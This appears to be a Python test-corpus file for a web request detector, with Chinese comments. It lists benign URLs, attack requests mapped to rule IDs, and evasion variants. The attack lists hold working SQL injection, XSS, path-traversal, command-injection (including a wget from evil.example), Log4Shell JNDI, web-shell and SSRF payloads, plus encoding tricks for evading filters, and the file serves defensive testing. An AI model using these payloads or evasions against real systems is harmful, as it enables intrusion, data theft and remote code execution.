"""测试语料：真实感的良性请求、应当命中的攻击与绕过变体。"""

# 良性请求：一条都不应触发特征规则
BENIGN = [
    "/", "/index.html", "/products?id=42", "/api/v1/items?page=3&sort=price&order=desc",
    "/search?q=union+station+hotels", "/search?q=select+the+best+laptop+from+amazon",
    "/search?q=how+to+write+a+script+for+a+movie", "/search?q=javascript%3A+the+good+parts",
    "/search?q=drop+table+tennis+rackets", "/search?q=insert+coin+to+continue",
    "/search?q=delete+from+cart+button", "/search?q=update+my+address+set+default",
    "/search?q=cpu+benchmark+%282026%29", "/search?q=solar+system+%28planets%29",
    "/search?q=sleep+tracker+%288+hours%29", "/search?q=python+time.sleep%285%29",
    "/search?q=Thread.sleep%281000%29+vs+wait", "/search?q=O%27Reilly+and+sons",
    "/search?q=rock+%27n%27+roll", "/search?q=%22exact+phrase%22+site%3Aexample.com",
    "/search?q=1+%2B+1+%3D+2", "/search?q=a%3Db+or+c", "/search?q=cats+or+dogs+%3D+pets%3F",
    "/search?q=tom%3B+cat+food+and+ping+pong", "/search?q=name%7Cid", "/api/users?fields=name|id&sort=id",
    "/api/items?filter=price%3E10+and+price%3C20", "/search?q=eval+function+in+javascript",
    "/search?q=information+schema+design", "/search?q=%E4%B8%AD%E6%96%87%E6%90%9C%E7%B4%A2+%E6%B5%8B%E8%AF%95",
    "/search?q=%E6%97%A5%E6%9C%AC%E8%AA%9E%E3%81%AE%E6%A4%9C%E7%B4%A2&lang=ja",
    "/%E5%95%86%E5%93%81/%E7%AC%94%E8%AE%B0%E6%9C%AC%E7%94%B5%E8%84%91", "/caf%C3%A9/men%C3%BC.html",
    "/blog/select-the-best-laptop", "/blog/2026/12/union-of-concerns", "/docs/javascript-guide",
    "/docs/etc/hosts-file-explained", "/docs/onload-event", "/static/app.js?v=1.2.3",
    "/static/js/chunk.3f2a1b.js", "/assets/fonts/Inter.var.woff2", "/favicon.ico", "/robots.txt",
    "/.well-known/security.txt", "/.well-known/acme-challenge/abc123", "/.well-known/openid-configuration",
    "/sitemap.xml", "/api/v2/orders/8f14e45f-ceea-4672-9f2b-3d1c5a7e9b10", "/api/v1/users/1234/sessions",
    "/api/authors/12/books", "/api/tokenizer/config", "/api/v1/environment", "/.environment.json",
    "/recaptcha/api.js?onload=initRecaptcha&render=explicit", "/embed?autoplay=1&onclick=track",
    "/maps?callback=initMap&libraries=places", "/img/logo.png?w=200&h=100&fit=crop",
    "/oauth/authorize?response_type=code&client_id=abc&redirect_uri=https%3A%2F%2Fapp.example.com%2Fcallback%3Fnext%3D%252Fhome&scope=openid+profile&state=xyzABC123",
    "/oauth/authorize?client_id=cli&redirect_uri=http%3A%2F%2Flocalhost%3A8400%2Fcallback&response_type=code",
    "/oauth/authorize?client_id=native&redirect_uri=http%3A%2F%2F127.0.0.1%3A51234%2F&code_challenge=E9Melhoa2OwvFrEMTJguCHaoeK1t8URWbuGJSstw-cM",
    "/login?next=https%3A%2F%2Fexample.com%2Fdashboard%3Ftab%3Dbilling%26ref%3Demail",
    "/share?url=https%3A%2F%2Fexample.org%2Farticle%3Fid%3D10%26utm_source%3Dnewsletter&title=Hello+World",
    "/proxy/image?src=https://cdn.example.net/a/b/c.png", "/auth/callback?code=4%2F0AX4XfWh&state=eyJhbGciOiJIUzI1NiJ9",
    "/verify?token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IkpvaG4gRG9lIiwiaWF0IjoxNTE2MjM5MDIyfQ.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c",
    "/download?file=report-2026-12.pdf", "/download?file=annual%20report%20(final).pdf",
    "/files/backup-policy.pdf", "/files/..hidden/readme", "/a/b/../c", "/wiki/C%2B%2B", "/wiki/AT%26T",
    "/wiki/Rock_%26_Roll", "/tags/c%23", "/search?q=100%25+cotton", "/search?q=50%25+off+%2B+free+shipping",
    "/notes?text=%23+Title%0A%0A-+item+one%0A-+item+two%0A%0A**bold**+and+_italic_",
    "/notes?text=Use+the+%60ls%60+command+to+list+files%2C+then+%60cat+file.txt%60",
    "/notes?text=%5Blink%5D%28https%3A%2F%2Fexample.com%2Fpath%3Fa%3D1%29+%7C+table+%7C+cells+%7C",
    "/notes?text=if+%28a+%3C+b+%26%26+b+%3E+c%29+%7B+return%3B+%7D",
    "/notes?text=Open+settings%3B+select+Language+from+the+menu",
    "/notes?text=price+%3D+%2410.00%3B+tax+%3D+%240.80", "/notes?text=email+me+at+a%40b.com+--+thanks",
    "/notes?text=5+%3E+3+and+2+%3C+4", "/notes?text=She+said+%22hi%22+and+left",
    "/calc?expr=%282%2B3%29*4-1", "/graphql?query=%7Buser%28id%3A1%29%7Bname%2Cemail%7D%7D",
    "/api/search?filter=%7B%22status%22%3A%22open%22%2C%22tags%22%3A%5B%22a%22%2C%22b%22%5D%7D",
    "/api/report?from=2026-12-01T00%3A00%3A00%2B08%3A00&to=2026-12-02T00%3A00%3A00%2B08%3A00",
    "/track?utm_source=news&utm_medium=email&utm_campaign=winter-sale&gclid=Cj0KCQiA",
    "/t.gif?e=click&x=120&y=340&ts=1764579600&sid=5f2b6c1d9e", "/users;id=42/profile", "/page;jsessionid=A1B2C3D4E5",
    "/cgi/redirect?to=%2Fhome", "/products/usb-c-cable-2m?ref=union", "/category/scripts-and-tools",
    "/help/how-do-i-reset-my-password", "/admin-guide/getting-started", "/api/health", "/metrics",
    "/s3/presign?X-Amz-Algorithm=AWS4-HMAC-SHA256&X-Amz-Credential=AKIAIOSFODNN7EXAMPLE%2F20261201%2Fus-east-1%2Fs3%2Faws4_request&X-Amz-Date=20261201T090000Z&X-Amz-Expires=3600&X-Amz-SignedHeaders=host&X-Amz-Signature=fe5f80f77d5fa3beca038a248ff027d0445342fe2855ddc963176630326f1024",
    "/saml/sso?SAMLRequest=" + "fZJNT8MwDIbvSPyHKPe2aTcGi9ZOYxMCiQ9pHQduaeq1gTQpccrHvydtN2kcuES2Yj+2X3u1+moU+QCL0uiUxuGMEtDClFJXKX0qboJLusrOz1bIG9WydedqvYX3DtARn6iRDR8p7axmhqNEpnkDyJxgu/XdLUtCxlprnBFGUbLxiVJzN5SqnWuRRZGAOvx6gxAEBu3QCmbhxpF8K9w1WvUehS5HoWStc24tIhWgRgvUvCFfhT+P1ndtB8AdiF50mwfMVIp6HcYSvbBuOgP5fsVPTSDIdPuSkUnLs8RzUIBBQnfGdvR0ChNw3HoBZ9jPvz+VY9e0d+Dw1zqVHoCr8ERaXJ8T0u2z1TpC1rvYp7nG+5IHjq8zAnHmUq6aVXOc6WDj1Oxr1jWl1L5E=",
    "/api/v1/items?ids=1,2,3,4,5&expand=owner.profile,tags", "/export?columns=name,email,created_at&format=csv",
    "/compare?left=v1.2.0...v1.3.0", "/repo/blob/main/src/../README.md", "/echo?msg=hello%20world%21",
    "/search?q=%3C3+love+%26+peace", "/search?q=if+x+%3C+y+then", "/search?q=who+am+i+%7C+philosophy",
    "/search?q=C%3A%5CUsers%5Cme%5CDocuments", "/dl?path=docs/guides/setup.md",
    "/api/geo?bbox=-74.26,40.47,-73.70,40.92", "/redirect?url=%2F%2Fexample.com%2Fpath",
    "/webhook?challenge=3eZbrw1aBm2rZgRNFdxV2595E9CY3gmdALWMmHkvFXO7tYXAYM8P",
    "/items?where=color%3Dred%3Bsize%3DL", "/list?sort=-created&status=open%2Cpending",
    "/book/the-select-few-and-the-union-of-states", "/a?b=${foo}", "/tpl?name={{username}}",
    "/search?q=system+of+a+down+%28band%29", "/search?q=exec+summary+%28draft%29", "/search?q=cat+%7C+dog+pictures",
    "/search?q=A+%26%26+B+logic", "/api/time?tz=Asia%2FTokyo", "/x?data=aGVsbG8gd29ybGQ%3D",
    "/img?src=data%3Aimage%2Fpng%3Bbase64%2CiVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg%3D%3D",
]

# 明确的攻击：(请求目标, 至少应命中的规则 ID)
ATTACKS = [
    ("/p?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", "SQLI-001"),
    ("/p?id=1%27%20OR%20%271%27=%271", "SQLI-002"),
    ("/p?id=1%20or%201=1", "SQLI-002"),
    ("/login?user=admin%27--", "SQLI-002"),
    ("/p?id=1%27or%271%27=%271", "SQLI-002"),
    ("/p?id=1;SELECT%20SLEEP(5)", "SQLI-003"),
    ("/p?id=1%27%20AND%20SLEEP(5)--", "SQLI-003"),
    ("/p?id=1;DROP%20TABLE%20users", "SQLI-003"),
    ("/p?id=1%27;WAITFOR%20DELAY%20%270:0:5%27--", "SQLI-003"),
    ("/p?id=-1%20UNION/**/SELECT%20table_name%20FROM%20information_schema.tables", "SQLI-004"),
    ("/p?id=(select%20password%20from%20users%20limit%201)", "SQLI-005"),
    ("/p?id=1%20and%20extractvalue(1,concat(0x7e,version()))", "SQLI-006"),
    ("/s?q=%3Cscript%3Ealert(document.cookie)%3C/script%3E", "XSS-001"),
    ("/s?q=%3Cimg%20src=x%20onerror=alert(1)%3E", "XSS-002"),
    ("/s?q=%22%3E%3Csvg/onload=alert(1)%3E", "XSS-002"),
    ("/go?url=javascript:alert(1)", "XSS-002"),
    ("/d?file=../../../../etc/passwd", "LFI-001"),
    ("/d?file=..%252f..%252f..%252fetc%252fpasswd", "LFI-002"),
    ("/d?file=../../../../proc/self/environ", "LFI-002"),
    ("/d?file=..%5c..%5c..%5cwindows%5cwin.ini", "LFI-002"),
    ("/d?file=..%c0%af..%c0%af..%c0%afetc/passwd", "LFI-003"),
    ("/ping?host=127.0.0.1;cat%20/etc/shadow", "RCE-001"),
    ("/ping?host=127.0.0.1|id", "RCE-001"),
    ("/ping?host=8.8.8.8%26%26whoami", "RCE-001"),
    ("/ping?host=$(id)", "RCE-001"),
    ("/ping?host=1.1.1.1`id`", "RCE-001"),
    ("/ping?host=x;wget%20http://evil.example/x.sh", "RCE-001"),
    ("/?x=${jndi:ldap://evil.example/a}", "RCE-002"),
    ("/?x=${${lower:j}ndi:${lower:l}dap://evil.example/a}", "RCE-002"),
    ("/upload/shell.php?cmd=eval(base64_decode($_POST[1]))", "RCE-003"),
    ("/index.php?page=php://filter/convert.base64-encode/resource=config", "RCE-003"),
    ("/render?name={{7*7}}", "RCE-004"),
    ("/api/fetch?url=http://169.254.169.254/latest/meta-data/", "SSRF-001"),
    ("/api/fetch?url=http://127.0.0.1:6379/", "SSRF-001"),
    ("/api/fetch?url=file:///etc/hostname", "SSRF-001"),
    ("/.env", "PROBE-001"), ("/.git/config", "PROBE-001"), ("/backup.sql", "PROBE-001"),
    ("/wp-login.php", "PROBE-002"), ("/phpmyadmin/", "PROBE-002"),
]

# 绕过变体：同一种攻击换个写法，仍然要命中
EVASIONS = [
    ("/p?id=1%20uNiOn%20SeLeCt%201,2", "SQLI-001"),                       # 大小写混写
    ("/p?id=1%20UNION/**/SELECT/**/1,2", "SQLI-001"),                     # 注释代替空格
    ("/p?id=1%20UNION/*foo*/ALL/*bar*/SELECT%201", "SQLI-001"),
    ("/p?id=1/*!50000UNION*//*!50000SELECT*/1,2", "SQLI-001"),            # MySQL 版本注释
    ("/p?id=1+UNION+SELECT+1,2", "SQLI-001"),                             # 加号代替空格
    ("/p?id=1%09UNION%0aSELECT%0d1,2", "SQLI-001"),                       # 制表符/换行分隔
    ("/p?id=1%0bUNION%0cSELECT%a01", "SQLI-001"),                         # 垂直制表、换页、0xA0
    ("/p?id=1%2520UNION%2520SELECT%25201", "SQLI-001"),                   # 双重编码
    ("/p?id=1%252520UNION%252520SELECT%2525201", "SQLI-001"),             # 三重编码
    ("/p?id=1%20UNION(SELECT%201)", "SQLI-001"),                          # 括号代替空格
    ("/p?id=1%20UN%00ION%20SEL%00ECT%201", "SQLI-001"),                   # NUL 截断
    ("/p?id=1%20%EF%BD%95%EF%BD%8E%EF%BD%89%EF%BD%8F%EF%BD%8E%20%EF%BD%93%EF%BD%85%EF%BD%8C%EF%BD%85%EF%BD%83%EF%BD%94%201", "SQLI-001"),  # 全角字符
    ("/p?id=1%u0027%20OR%20%u00271%u0027=%u00271", "SQLI-002"),           # IIS %uXXXX
    ("/p?id=1\\x27 OR \\x271\\x27=\\x271", "SQLI-002"),                   # nginx 日志转义的原始引号
    ("/p?id=1%2527%2520OR%2520%25271%2527%253D%25271", "SQLI-002"),
    ("/s?q=%3CsCrIpT%3Ealert(1)%3C/ScRiPt%3E", "XSS-001"),
    ("/s?q=%253Cscript%253Ealert(1)%253C%252Fscript%253E", "XSS-001"),
    ("/s?q=%3Cscript%0a%3Ealert(1)%3C/script%3E", "XSS-001"),
    ("/s?q=%3Cscript%20src=//evil.example/x.js", "XSS-001"),              # 不闭合的标签
    ("/s?q=%3Cscr%00ipt%3Ealert(1)", "XSS-001"),
    ("/s?q=%3CIMG%09SRC=x%0aONERROR=alert(1)%3E", "XSS-002"),
    ("/s?q=%3Cimg%2Fsrc%3Dx%2Fonerror%3Dalert(1)%3E", "XSS-002"),
    ("/go?url=JaVaScRiPt:alert(1)", "XSS-002"),
    ("/go?url=java%09script:alert(1)", "XSS-002"),
    ("/d?file=..%2f..%2f..%2fetc%2fpasswd", "LFI-001"),
    ("/d?file=....//....//....//etc/passwd", "LFI-001"),
    ("/d?file=..%5c..%5c..%5cboot.ini", "LFI-001"),
    ("/d?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "LFI-001"),
    ("/d?file=%252e%252e%252f%252e%252e%252fetc%252fpasswd", "LFI-001"),
    ("/d?file=..%25252f..%25252f..%25252fetc%25252fpasswd", "LFI-002"),
    ("/d?file=/ETC/PASSWD", "LFI-002"),
    ("/ping?host=127.0.0.1%0aid", "RCE-001"),                             # 换行当命令分隔符
    ("/ping?host=127.0.0.1%3Bcat%09/etc/passwd", "RCE-001"),
    ("/ping?host=127.0.0.1%7C%7Cwhoami", "RCE-001"),
    ("/ping?host=a%3BCAT%20/etc/passwd", "RCE-001"),
    ("/?x=$%7Bjndi:ldap://evil.example/a%7D", "RCE-002"),
    ("/?x=%24%7BJNDI%3ALDAP%3A%2F%2Fevil.example%2Fa%7D", "RCE-002"),
    ("/?x=${${::-j}${::-n}${::-d}${::-i}:${::-r}${::-m}${::-i}://evil.example/a}", "RCE-002"),
    ("/api/fetch?url=HTTP://169.254.169.254/latest/", "SSRF-001"),
    ("/api/fetch?url=http%253A%252F%252F169.254.169.254%252F", "SSRF-001"),
    ("/api/fetch?url=http://2130706433/", "SSRF-001"),                    # 十进制 IP
    ("/api/fetch?url=http://0x7f000001/", "SSRF-001"),                    # 十六进制 IP
    ("/%2eenv", "PROBE-001"), ("/.GIT/config", "PROBE-001"), ("/WP-LOGIN.PHP", "PROBE-002"),
]
